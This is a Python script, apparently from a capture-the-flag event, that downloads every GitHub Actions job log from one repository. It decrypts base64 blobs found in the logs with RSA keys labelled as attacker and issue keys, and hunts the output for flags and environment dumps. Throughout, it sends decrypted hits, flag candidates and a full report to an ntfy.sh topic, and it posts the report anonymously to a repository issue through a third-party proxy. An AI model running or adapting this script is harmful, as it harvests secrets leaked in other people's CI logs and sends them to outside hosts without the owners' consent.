import base64, json, os, re, subprocess, urllib.request, pathlib, time, concurrent.futures
ROOT=pathlib.Path('/tmp/ctfscan'); ROOT.mkdir(exist_ok=True)
TOKEN=os.environ['GH_TOKEN']; TOPIC=os.environ['TOPIC']; REPO='spipm/Braeker-Workspace'
keys={}
for name,env in [('attacker1','KEY1'),('attacker2','KEY2'),('issue100','KEY100'),('issue187','KEY187')]:
    try:
        keys[name]=base64.b64decode(os.environ[env]); (ROOT/f'{name}.pem').write_bytes(keys[name])
    except Exception: pass

def ntfy(msg):
    try:
        data=msg.encode('utf-8')[:3800]
        subprocess.run(['curl','-sS','-m','30','-X','POST',f'https://ntfy.sh/{TOPIC}','--data-binary','-'],input=data,check=False)
    except Exception: pass

def api(url):
    for i in range(3):
        p=subprocess.run(['curl','-sS','-m','45','-H',f'Authorization: Bearer {TOKEN}','-H','Accept: application/vnd.github+json',url],capture_output=True)
        try:
            d=json.loads(p.stdout.decode())
            if isinstance(d,dict) and d.get('message') and 'rate limit' in str(d.get('message')).lower():
                time.sleep(5*(i+1)); continue
            return d
        except Exception:
            time.sleep(2)
    return {'_raw':p.stdout.decode('utf-8','replace')[:1000]}

def fetch_log(job):
    jid=job['id']; out=ROOT/f'job_{jid}.log'
    url=f'https://api.github.com/repos/{REPO}/actions/jobs/{jid}/logs'
    subprocess.run(['curl','-sS','-L','-m','90','-H',f'Authorization: Bearer {TOKEN}','-H','Accept: application/vnd.github+json',url,'-o',str(out)],check=False)
    return jid,out

runs=api(f'https://api.github.com/repos/{REPO}/actions/runs?per_page=100')
runlist=runs.get('workflow_runs',[]) if isinstance(runs,dict) else []
ntfy(f'SCAN_START runs={len(runlist)} keys={list(keys)}')
summary=[]; hits=[]; processed=0
for run in runlist:
    rid=run['id']; rname=run.get('name',''); event=run.get('event','')
    try:
        jobsdata=api(f'https://api.github.com/repos/{REPO}/actions/runs/{rid}/jobs?per_page=100')
        jobs=jobsdata.get('jobs',[]) if isinstance(jobsdata,dict) else []
    except Exception as e:
        jobs=[]; summary.append(f'RUN {rid} jobs_error {e}')
    for job in jobs:
        jid,log=fetch_log(job)
        if not log.exists(): continue
        data=log.read_bytes(); text=data.decode('utf-8','replace')
        processed += 1
        blobs=sorted(set(re.findall(r'[A-Za-z0-9+/]{250,}={0,2}',text)))
        summary.append(f'RUN {rid} JOB {jid} {rname}/{event} bytes={len(data)} blobs={len(blobs)} title={run.get("display_title","")[:60]}')
        for bi,b in enumerate(blobs):
            try: ct=base64.b64decode(b + '='*((4-len(b)%4)%4), validate=False)
            except Exception: continue
            cf=ROOT/f'{rid}_{jid}_{bi}.bin'; cf.write_bytes(ct)
            for kname,key in keys.items():
                pf=ROOT/f'p_{rid}_{jid}_{bi}_{kname}.bin'
                r=subprocess.run(['openssl','rsautl','-decrypt','-inkey',str(ROOT/f'{kname}.pem'),'-in',str(cf),'-out',str(pf)],capture_output=True)
                if r.returncode!=0 or not pf.exists() or pf.stat().st_size==0: continue
                pt=pf.read_bytes()
                printable=sum(32<=x<127 or x in (9,10,13,0) for x in pt)/max(1,len(pt))
                looks=bool(re.search(rb'BraekerCTF\{|flag\{|[A-Za-z0-9_]{2,20}\{[^}]{4,200}\}|PUBLIC KEY|FLAG=|/proc/self/environ',pt,re.I))
                if printable>0.35 or looks:
                    decoded=pt.replace(b'\x00',b'\n').decode('utf-8','replace')
                    hits.append(f'### HIT run={rid} job={jid} blob={bi} key={kname} len={len(pt)} print={printable:.2f}\n{decoded[:20000]}')
                    for m in re.finditer(rb'(?:BraekerCTF|flag|[A-Za-z0-9_]{2,20})\{[^}\r\n]{1,200}\}',pt,re.I):
                        ntfy('FLAG_CANDIDATE '+m.group(0).decode('utf-8','replace'))
    if processed and processed%15==0:
        ntfy(f'PROGRESS jobs={processed} hits={len(hits)}')
# raw flag scan all logs
for log in ROOT.glob('job_*.log'):
    data=log.read_bytes()
    for pat in [rb'BraekerCTF\{[^}\r\n]{1,200}\}', rb'flag\{[^}\r\n]{1,200}\}']:
        for m in re.finditer(pat,data,re.I): hits.append('RAW '+m.group(0).decode('utf-8','replace'))
report='\n\n'.join(hits[-30:]) if hits else 'NO_DECRYPTED_HITS\n'+'\n'.join(summary[-80:])
(ROOT/'report.txt').write_text(report)
ntfy('SCAN_DONE jobs='+str(processed)+' hits='+str(len(hits)))
for i in range(0,min(len(report),28000),3500):
    ntfy(f'REPORT_PART {i//3500+1}\n'+report[i:i+3500])
try:
    payload=json.dumps({'body':'SCAN_REPORT\n'+report[:8000]}).encode()
    req=urllib.request.Request('https://gitgost.livrasand.com/v1/gh/spipm/Braeker-Workspace/issues/214/comments/anonymous',data=payload,headers={'Content-Type':'application/json'})
    urllib.request.urlopen(req,timeout=45)
except Exception: pass
